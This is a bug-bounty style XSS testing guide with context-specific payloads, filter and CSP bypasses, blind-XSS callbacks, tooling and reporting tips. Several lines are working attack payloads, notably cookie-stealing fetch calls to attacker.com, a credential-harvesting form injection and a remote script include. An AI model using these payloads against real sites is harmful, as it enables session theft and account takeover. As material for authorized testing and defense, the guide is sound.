# XSS — Cross-Site Scripting

## Overview
XSS allows attackers to inject client-side scripts into web pages viewed by other users. Impact ranges from session theft to full account takeover and internal network access.

---

## Why It Happens
- Insufficient output encoding (context-unaware sanitization)
- Trusting user-controlled data in DOM manipulation (`innerHTML`, `eval`, `document.write`)
- CSP misconfigurations or missing headers
- Framework misconfiguration (template injection in render functions)
- Sanitizer bypasses via unusual HTML/SVG/namespace constructs

---

## Testing Mindset
- Context is everything: HTML body, HTML attribute, JS string, URL, CSS — each requires different payloads
- Stored XSS in admin-visible areas is higher impact than reflected
- SVG/file upload XSS is often missed and harder to catch
- DOM XSS lives in JS — read the source, trace user input to dangerous sinks
- Think about post-exploitation: what can JS access? Admin panel? Internal APIs? Cookies?

---

## Where To Test
- All user-input fields: name, bio, comment, message, address
- Search bars (reflected)
- Error messages that echo user input
- File name in upload functionality
- SVG file upload
- PDF generation from user content
- URL parameters reflected in page
- HTTP headers echoed in responses (User-Agent, Referer, custom headers)
- JSON API responses rendered in a SPA
- Webhook/integration configuration fields
- Email templates with user-controlled content

---

## Testing Methodology

### Step 1 — Identify Reflection Points
- Inject a unique string (e.g., `xsstest1234`) and search the response for it
- Identify the context: inside tag, inside attribute, inside JS, inside URL
- Check both the immediate response and any pages that display the stored value

### Step 2 — Test Basic Payloads by Context

**HTML Body:**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

**HTML Attribute:**
```html
" onmouseover="alert(1)
" autofocus onfocus="alert(1)
```

**JavaScript String:**
```js
'-alert(1)-'
\'-alert(1)//
</script><script>alert(1)</script>
```

**URL context:**
```
javascript:alert(1)
```

### Step 3 — WAF/Filter Bypass Techniques
- Mixed case: `<ScRiPt>alert(1)</ScRiPt>`
- HTML entities: `&lt;script&gt;` (check if decoded before rendering)
- URL encoding: `%3Cscript%3E`
- Double encoding: `%253Cscript%253E`
- Null bytes: `<scri%00pt>`
- HTML comments: `<scr<!-- -->ipt>`
- SVG namespace: `<svg><script>alert(1)</script></svg>`
- Unicode: `<script>\u0061lert(1)</script>`
- Event handlers with whitespace: `<img src=x onerror =  "alert(1)">`
- Template literals: `` `${alert(1)}` ``
- Base64 data URI: `<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">`

### Step 4 — DOM XSS
- Check JS source for dangerous sinks:
  - `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout(string)`, `location.href`
- Trace how `location.search`, `location.hash`, `document.referrer` flow into sinks
- Test via URL fragment: `https://target.com/page#<img src=x onerror=alert(1)>`
- Use Browser DevTools → Sources to search for dangerous function calls

### Step 5 — XSS via File Upload
- Upload an SVG file with embedded JS:
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <circle cx="50" cy="50" r="40"/>
</svg>
```
- Try XSS via filename: `"><img src=x onerror=alert(1)>.jpg`
- Create malformed JPEG/PNG with XSS payload in EXIF metadata (if metadata is reflected)

### Step 6 — Blind XSS
- Use a callback URL (Burp Collaborator, XSS Hunter, interactsh)
- Payload: `<script src="https://YOUR_COLLAB/xss.js"></script>`
- Inject in fields that may be viewed by admins: support tickets, feedback forms, user-agent, report names
- Monitor for incoming HTTP requests to your callback domain

### Step 7 — Post-Exploitation Payloads (for Impact Demonstration)
```js
// Session cookie theft (if no HttpOnly)
fetch('https://attacker.com/?c=' + document.cookie)

// Credential harvesting
document.body.innerHTML = '<form action="https://attacker.com/steal">...'

// Internal request (demonstrate SSRF from browser)
var r = new XMLHttpRequest();
r.open('GET', 'https://internal.target.com/admin', false);
r.send();
```

### Step 8 — DOM Clobbering, Prototype-Pollution Gadgets & Sanitizer Bypass
When `<script>` is blocked by a sanitizer or CSP, pivot to script-less and gadget-based XSS:
- **DOM clobbering**: inject `id`/`name` elements to shadow a global the app reads into a sink (`script.src`, `innerHTML`). See [DOM_Clobbering.md](DOM_Clobbering.md).
- **Prototype-pollution gadgets**: pollute `Object.prototype.src`/`.template` that a script-loader/sanitizer reads → DOM XSS. See [Prototype_Pollution.md](Prototype_Pollution.md).
- **Mutation XSS (mXSS)**: payloads that are safe as parsed but become active after the browser re-serializes/re-parses (`innerHTML` round-trips) — e.g. `<noscript>`/`<template>`/foreign-content (SVG/MathML) namespace confusion.
- **DOMPurify bypasses**: track the current version; known bypasses use nesting, namespace confusion, or `id`/`name` clobbering. If `RETURN_DOM`/custom config is used, test its specific gaps.
- **Tooling**: Burp **DOM Invader** has dedicated DOM-clobbering and prototype-pollution modes.

---

## Practical Test Cases

- `<img src=x onerror=alert(document.domain)>` in every input
- `javascript:alert(1)` in URL/link fields
- SVG file upload with `onload=alert(1)`
- Filename: `"><svg onload=alert(1)>.png`
- `User-Agent: <script>alert(1)</script>` if UA is logged/displayed
- `X-Forwarded-For: <script>alert(1)</script>` in admin logs
- Search: `"><script>alert(1)</script>` — reflected in response?
- DOM: `#<img src=x onerror=alert(1)>` in URL fragment
- Blind XSS in support ticket subject/body
- XSS in username that appears in other users' dashboards (stored, higher impact)
- Markdown injection: `[click](javascript:alert(1))`
- CSP bypass via allowed CDN: `<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.js"></script>` + `<div ng-app ng-csp>{{constructor.constructor('alert(1)')()}}</div>`

---

## Burp Suite Testing

- **Proxy → Intercept**: inject probing string in every field
- **Scanner**: active scan for reflected XSS (good starting point)
- **Intruder**: fuzz multiple parameters with XSS wordlist
- **DOM Invader** (Burp browser extension): automatically traces DOM XSS sources and sinks
- **Collaborator**: receive blind XSS callbacks

---

## Automation Ideas

- **DOM Invader** (Burp built-in) — best for DOM XSS
- `dalfox` — fast XSS scanning: `dalfox url "https://target.com/search?q=FUZZ"`
- `kxss` — passive pipeline XSS finder from URL lists
- XSS Hunter / interactsh — blind XSS collection
- `nuclei -t vulnerabilities/xss/` for quick surface scan

---

## Common Developer Mistakes

- Sanitizing HTML on input but not on output (stored XSS)
- Using `innerHTML` with user-controlled data in React/Vue
- Trusting `DOMPurify` configured without `FORCE_BODY` on SVG inputs
- Reflecting raw user input in error messages
- Generating HTML server-side with string concatenation instead of template escaping

---

## Real Bug Bounty Scenarios

- **Stored XSS via display name**: username `<img src=x onerror=fetch('https://attacker.com/?c='+document.cookie)>` — displayed on other users' dashboards
- **SVG upload XSS**: avatar upload accepting SVG — `onload=alert(document.domain)` executes in the app's origin
- **Blind XSS in admin panel**: support ticket `title` field injects into admin ticket list — steals admin session cookie
- **DOM XSS via hash**: `/#javascript:alert(1)` in a single-page app that processes `location.hash` with `eval()`
- **XSS via EXIF**: image EXIF `Artist` field reflected in gallery page metadata display

---

## Chaining Opportunities

- **XSS + CSRF bypass**: XSS can read anti-CSRF tokens and make authenticated requests
- **XSS + Account Takeover**: steal session cookies or initiate password change
- **XSS + SSRF**: `XMLHttpRequest` to internal services from victim's browser
- **XSS + Information Disclosure**: read page content, localStorage, sessionStorage
- **XSS → Admin Panel Access**: blind XSS in admin-visible field → steal admin token

---

## Reporting Notes

- **Impact**: varies enormously — demonstrate full account takeover where possible
- **Evidence**: screenshot showing `alert(document.domain)` executing; domain confirms context
- **PoC**: minimal reproducible payload; avoid destructive payloads in reports
- **Severity**: P1 if stored + admin visible or ATO possible; P2 if stored + user data; P3 if self-XSS only

---

## References

- [PortSwigger XSS](https://portswigger.net/web-security/cross-site-scripting)
- [PayloadsAllTheThings XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
- [XSS Hunter](https://xsshunter.trufflesecurity.com/)
- [dalfox](https://github.com/hahwul/dalfox)
